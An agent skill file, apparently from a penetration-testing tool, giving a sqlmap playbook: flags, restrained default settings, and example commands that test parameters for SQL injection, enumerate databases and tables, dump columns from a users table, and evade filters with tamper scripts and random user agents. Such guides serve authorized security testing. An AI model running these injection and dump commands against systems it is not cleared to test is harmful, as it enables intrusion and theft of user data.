---
name: sqlmap
description: sqlmap target syntax, non-interactive execution, and common validation/enumeration workflows.
---
<!-- Modified by Samtek for Recon. Derived from Apache-2.0 Strix (OmniSecure Inc.). See NOTICE. -->

# sqlmap CLI Playbook

Official docs:
- https://github.com/sqlmapproject/sqlmap/wiki/usage
- https://sqlmap.org

Canonical syntax:
`sqlmap -u "<target_url_with_params>" [options]`

High-signal flags:
- `-u, --url <url>` target URL
- `-r <request_file>` raw HTTP request input
- `-p <param>` test specific parameter(s)
- `--batch` non-interactive mode
- `--level <1-5>` test depth
- `--risk 1` always: 2 adds queries built to be slow, 3 adds OR conditions that can change every row of an UPDATE
- `--technique=BEU` always: boolean, error and union. The default also sends stacked and time-based tests, which can delay once per row and block the database
- `--answers="extending=N"` always: with `--batch`, sqlmap otherwise raises level and risk by itself once it recognises the database
- `--forms` parse and test forms from target page
- `--cookie <cookie>` and `--headers <headers>` authenticated context
- `--timeout <seconds>` and `--retries <n>` transport stability
- `--tamper <scripts>` WAF/input-filter evasion
- `--random-agent` randomize user-agent
- `--ignore-proxy` bypass configured proxy
- `--dbs`, `-D <db> --tables`, `-D <db> -T <table> --columns`, `-D <db> -T <table> -C <cols> --dump`
- `--flush-session` clear cached scan state

Agent-safe baseline for automation:
`sqlmap -u "https://target.tld/item?id=1" -p id --batch --technique=BEU --level 2 --risk 1 --answers="extending=N" --timeout 10 --retries 1 --random-agent`

Common patterns:
- Baseline injection check:
  `sqlmap -u "https://target.tld/item?id=1" -p id --batch --technique=BEU --level 2 --risk 1 --answers="extending=N"`
- POST parameter testing:
  `sqlmap -u "https://target.tld/login" --data "user=admin&pass=test" -p pass --batch --technique=BEU --level 2 --risk 1 --answers="extending=N"`
- Form-driven testing:
  `sqlmap -u "https://target.tld/login" --forms --batch --technique=BEU --level 2 --risk 1 --answers="extending=N" --random-agent`
- Enumerate DBs:
  `sqlmap -u "https://target.tld/item?id=1" -p id --batch --technique=BEU --risk 1 --answers="extending=N" --dbs`
- Enumerate tables in DB:
  `sqlmap -u "https://target.tld/item?id=1" -p id --batch --technique=BEU --risk 1 --answers="extending=N" -D appdb --tables`
- Dump selected columns:
  `sqlmap -u "https://target.tld/item?id=1" -p id --batch --technique=BEU --risk 1 --answers="extending=N" -D appdb -T users -C id,email,role --dump`

Critical correctness rules:
- Always include `--batch` in automation to avoid interactive prompts.
- Keep target parameter explicit with `-p` when possible.
- Use `--flush-session` when retesting after request/profile changes.
- Every run carries `--technique=BEU --risk 1 --answers="extending=N"`. Start at `--level 1-2`; raise only the level.

Usage rules:
- Keep authenticated context (`--cookie`/`--headers`) aligned with manual validation state.
- Prefer narrow extraction (`-D/-T/-C`) over broad dump-first behavior.
- Do not use `-h`/`--help` during normal execution unless absolutely necessary.

Failure recovery:
- If results conflict with manual testing, rerun with `--flush-session`.
- If blocked by filtering/WAF, test targeted `--tamper` chains.
- If initial detection misses likely injection, increment `--level` gradually. Never raise `--risk` or add the `S` or `T` techniques.

If uncertain, query web_search with:
`site:github.com/sqlmapproject/sqlmap/wiki/usage sqlmap <flag>`
